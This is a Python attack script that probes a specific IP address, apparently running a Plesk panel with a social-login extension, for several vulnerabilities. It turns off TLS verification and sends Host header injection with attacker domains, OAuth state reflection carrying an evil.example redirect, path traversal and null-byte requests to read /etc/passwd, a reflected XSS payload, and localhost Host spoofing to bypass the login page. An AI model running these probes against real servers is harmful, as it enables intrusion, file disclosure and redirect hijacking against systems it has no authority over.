#!/usr/bin/env python3
import ssl, urllib.request, urllib.parse, json, re, base64
IP='51.91.106.131'; PORT=8443
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/124.0'
def get(path, host=None, method='GET', data=None, followctl=False):
    url='https://%s:%d%s'%(IP,PORT,path)
    body=urllib.parse.urlencode(data).encode() if data else None
    r=urllib.request.Request(url, data=body, method=method); r.add_header('User-Agent',UA)
    if host: r.add_header('Host',host)
    try:
        op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
        with op.open(r, timeout=25) as resp:
            return resp.status, resp.read().decode('utf-8','replace'), resp.headers
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace'), e.headers
    except Exception as e:
        return -1, 'EXC:%s'%e, None
def jwtdata(hdrs):
    out=[]
    c=hdrs.get('Set-Cookie') if hdrs else None
    if not c: return out
    for m in re.finditer(r'jwt-session=([^;]+)',c):
        p=m.group(1).split('.')[1]; p+='='*(-len(p)%4)
        try: out.append(json.loads(base64.urlsafe_b64decode(p)))
        except: pass
    return out
# A) host-header trust rendered into login_up and social-login links
print('== A) Host header tests ==')
for hh in ['evil.example','attacker.tld:8443','51.91.106.131']:
    c,t,h=get('/login_up.php',host=hh)
    ups=set(re.findall(r'redirect-plesk%3D([^"&\\]+)',t))
    dec=[urllib.parse.unquote(urllib.parse.unquote(u)) for u in ups]
    print(' host=%s code=%s nlinks=%d redirects=%s'%(hh,c,len(dec),sorted(set(d.split('/modules')[0] for d in dec))[:3]))
# B) state param reflected in login.php OAuth URL
print('== B) state reflection in login.php ==')
c,t,h=get('/modules/social-login/public/login.php?provider=google&state=MARK123PCT%7Credirect-plesk%3Dhttps%253A%252F%252Fevil.example%252F')
print(' mark_in_body=%s evil_in_body=%s len=%d'%('MARK123PCT' in t, 'evil.example' in t, len(t)))
# C) subpath static traversal for Plesk extensions (LFI)
print('== C) traversal ==')
for p in ['/modules/social-login/styles/main.css/../../../../../../etc/passwd',
          '/modules/social-login/styles/..%2f..%2f..%2f..%2f..%2fetc%2fpasswd',
          '/modules/social-login/styles/main.css%00.css',
          '/modules/social-login/styles/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd']:
    c,t,h=get(p); print(' %s -> %s len=%d %s'%(p[:70],c,len(t),'root:x:' in t))
# D) XSS reflection via provider param in error message?
print('== D) error reflect ==')
c,t,h=get('/modules/social-login/public/login.php?provider='+urllib.parse.quote('<img src=x onerror=alert(1)>'))
print(' reflected=%s len=%d'%('<img src=x onerror=alert(1)>' in t,len(t)))
# E) hosts: does login.php respond identically with any Host (login page bypass)?
print('== E) login.php host ==')
for hh in ['127.0.0.1','localhost']:
    c,t,h=get('/modules/social-login/public/login.php?provider=google',host=hh)
    print(' host=%s code=%s len=%d'%(hh,c,len(t)))
print('=== END3 ===')
